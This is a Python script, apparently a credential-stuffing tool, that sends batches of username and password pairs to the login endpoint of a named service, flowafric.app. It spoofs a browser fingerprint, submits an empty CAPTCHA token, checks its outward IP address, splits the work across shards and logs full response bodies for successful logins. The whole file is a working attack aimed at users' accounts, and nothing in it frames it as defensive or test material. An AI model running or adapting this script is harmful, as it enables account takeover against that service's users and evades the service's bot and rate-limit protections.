import os, json, time, sys
from curl_cffi import requests as creq

P = json.loads(os.environ["PAYLOAD"])
bfile = P.get("file")
if bfile:
    B = json.load(open(bfile))
    items = B["items"]; nsh = int(B.get("shards", 1))
else:
    B = {}
    items = P["items"]; nsh = int(P.get("shards", 1))
shard = int(os.environ.get("SHARD", "0"))
delay = float(P.get("delay", B.get("delay", 1.0)))
stop429 = bool(P.get("stop_on_429", False))
tag = P.get("tag", "x")
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1"
H = {"Accept": "application/json, text/plain, */*", "Accept-Language": "en-NG,en;q=0.9",
     "Content-Type": "application/json", "Origin": "https://flowafric.app", "Referer": "https://flowafric.app/",
     "X-Client-Platform": "web", "User-Agent": UA}
s = creq.Session(impersonate="chrome", headers=H)
ip = "?"
for u in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
    try:
        r = s.get(u, timeout=15); ip = r.text.strip()[:60]; break
    except Exception:
        pass
print("RESULT IP shard=%d ip=%s" % (shard, ip), flush=True)
for it in items:
    if it is None or it["i"] % nsh != shard:
        continue
    code = 0; text = ""; dt = 0.0
    for attempt in range(2):
        t0 = time.monotonic()
        try:
            r = s.post("https://api.flowafric.app/auth/login", json={"identifier": it["u"], "password": it["p"], "turnstile_token": ""}, timeout=30)
            code = r.status_code; text = r.text
        except Exception as e:
            code = 0; text = "EXC " + str(e)[:200]
        dt = round(time.monotonic() - t0, 3)
        if code in (0, 502, 503, 504) and attempt < 1:
            print("RESULT_RETRY %s i=%s c=%s shard=%d status=%d" % (tag, it["i"], it.get("c", ""), shard, code), flush=True)
            time.sleep(2.5)
            continue
        break
    lim = 4000 if code == 200 else 300
    safe = text.replace("\r", " ").replace("\n", " ")[:lim]
    print("RESULT %s i=%s c=%s shard=%d u=%s status=%d dt=%.3f body=%s" % (tag, it["i"], it.get("c", ""), shard, it["u"], code, dt, safe), flush=True)
    if code == 429 and stop429:
        print("RESULT STOP429 i=%s shard=%d" % (it["i"], shard), flush=True)
        break
    time.sleep(delay)
print("RESULT DONE shard=%d" % shard, flush=True)
